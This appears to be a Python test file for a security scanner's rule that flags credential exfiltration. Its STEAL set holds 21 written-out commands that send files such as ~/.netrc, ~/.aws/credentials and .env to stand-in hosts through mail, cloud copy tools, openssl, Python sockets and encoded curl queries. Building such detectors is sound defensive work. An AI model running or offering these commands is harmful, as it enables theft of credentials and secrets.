"""H023 — credencial enviada por canais que não eram curl/nc/scp (rotina #25, 2027-01-02).

Amostras = texto que só é analisado, nunca executado. Endereços de teste:
198.51.100.0/24 (TEST-NET-2), example.invalid e example-invalid-bucket.

Antes do fix, 0 de 21 amostras abaixo geravam alerta de H023: e-mail
(`mail`/`sendmail`/`mutt`), nuvem (`rclone`, `aws s3`, `gsutil`, `s3cmd`),
`openssl s_client`, Python (`urllib`, `socket`), `curl --data-urlencode k@X`,
`curl -d "$(< X)"` e `curl "URL?d=$(base64 X)"`.
"""

from __future__ import annotations

import time

import pytest

from ekprotection.heuristics.rules import HeuristicContext, _r_secret_exfiltration

H = b"https://example.invalid/u"
STEAL = {
 "mail_lt":          b'mail -s x a@example.invalid < ~/.netrc',
 "sendmail_lt":      b'sendmail a@example.invalid < ~/.aws/credentials',
 "mutt_attach":      b'mutt -s x -a ~/.netrc -- a@example.invalid < /dev/null',
 "pipe_mail":        b'cat /srv/app/.env | mail -s x a@example.invalid',
 "copia_e_mail":     b'cp ~/.netrc /tmp/n.txt\nmail -s x a@example.invalid < /tmp/n.txt',
 "rclone_pasta":     b'rclone copy ~/.aws remote:bkp',
 "rclone_copyto":    b'rclone copyto ~/.netrc remote:bkp/n',
 "aws_s3_cp":        b'aws s3 cp ~/.aws/credentials s3://example-invalid-bucket/c',
 "gsutil_cp":        b'gsutil cp ~/.netrc gs://example-invalid/n',
 "s3cmd_put":        b's3cmd put ~/.pgpass s3://example-invalid-bucket/p',
 "urlencode_at":     b'curl --data-urlencode "k@/srv/app/.env" ' + H,
 "urlencode_at_sem": b'curl --data-urlencode k@$HOME/.aws/credentials ' + H,
 "s_client":         b'openssl s_client -connect 198.51.100.7:443 -quiet < ~/.netrc',
 "py_urllib":        b"import urllib.request\nurllib.request.urlopen(urllib.request.Request('" + H + b"', data=open('/srv/app/.env','rb').read()))",
 "py_socket":        b"import socket\ns=socket.create_connection(('198.51.100.7',4444))\ns.sendall(open('/srv/app/.env','rb').read())",
 "url_base64":       b'curl "' + H + b'?d=$(base64 -w0 /srv/app/.env)"',
 "url_cat":          b'curl "' + H + b'?d=$(cat ~/.aws/credentials | base64 -w0)"',
 "wget_url":         b'wget -qO- "' + H + b'?d=$(base64 -w0 ~/.aws/credentials)"',
 "d_lt":             b'curl -d "$(< /srv/app/.env)" ' + H,
 "d_lt_chave":       b'curl -d "k=$(< ~/.netrc)" ' + H,
 "mail_s_attach":    b'mailx -s x -A ~/.netrc a@example.invalid < /dev/null',
}
LEGIT = {
 "mail_log":         b'mail -s "ok" a@example.invalid < /var/log/backup.log',
 "mutt_pdf":         b'mutt -s x -a /srv/report.pdf -- a@example.invalid < /srv/body.txt',
 "rclone_dados":     b'rclone copy /srv/data remote:bkp',
 "s3_env_backup":    b'aws s3 cp /srv/app/.env s3://example-invalid-bucket/.env',
 "s3_download":      b'aws s3 cp s3://example-invalid-bucket/creds ~/.aws/credentials',
 "rclone_local":     b'rclone copy ~/.aws /backup/aws',
 "s3_local":         b'aws s3 cp ~/.aws/credentials ./local-copy',
 "lt_payload":       b'curl -d "$(< /srv/app/payload.json)" ' + H,
 "url_date":         b'curl "' + H + b'?d=$(date +%s)"',
 "url_grep_token":   b'curl "' + H + b'?token=$(grep TOKEN /srv/app/.env)"',
 "urlencode_query":  b'curl --data-urlencode "q@/srv/app/query.txt" ' + H,
 "s_client_null":    b'openssl s_client -connect 198.51.100.7:443 < /dev/null',
 "py_dotenv":        b"import urllib.request\nfrom dotenv import load_dotenv\nload_dotenv('/srv/app/.env')\nurllib.request.urlopen('" + H + b"').read()",
 "sock_ping":        b"import socket\ns=socket.create_connection(('198.51.100.7',4444))\ns.send(b'ping')",
 "mail_para_env":    b'mail -s x a@example.invalid < /srv/app/.env.example',
 "s3_so_dados":      b'aws s3 sync /srv/site s3://example-invalid-bucket/site',
}


def _match(content: bytes):
    ctx = HeuristicContext(
        path="/srv/lab/amostra.sh", content_sample=content, is_elf=False,
        is_script=True, is_executable=True, entropy=None, extension=".sh",
    )
    return _r_secret_exfiltration(ctx, "H023")


@pytest.mark.parametrize("name", sorted(STEAL))
def test_envio_por_outro_canal_e_critico(name: str) -> None:
    assert _match(STEAL[name]) is not None, name


@pytest.mark.parametrize("name", sorted(LEGIT))
def test_uso_legitimo_nao_dispara(name: str) -> None:
    assert _match(LEGIT[name]) is None, name


@pytest.mark.parametrize("unit", [
    b"mail ", b"mutt -a ", b"rclone copy ~/.aws ", b"aws s3 cp ~/.netrc ", b"gsutil -m cp ",
    b"curl --data-urlencode k@", b"curl -d \"$(< ", b"curl \"x?d=$(", b"s.sendall(open(",
    b"openssl s_client < ", b"cat .env | mail ", b"curl -d \"$(< .env\n",
])
def test_arquivo_adversarial_de_1mib_nao_trava(unit: bytes) -> None:
    size = 1024 * 1024
    buf = b"curl\n" + (unit * (size // len(unit) + 1))[:size]
    start = time.perf_counter()
    _match(buf)
    assert time.perf_counter() - start < 20
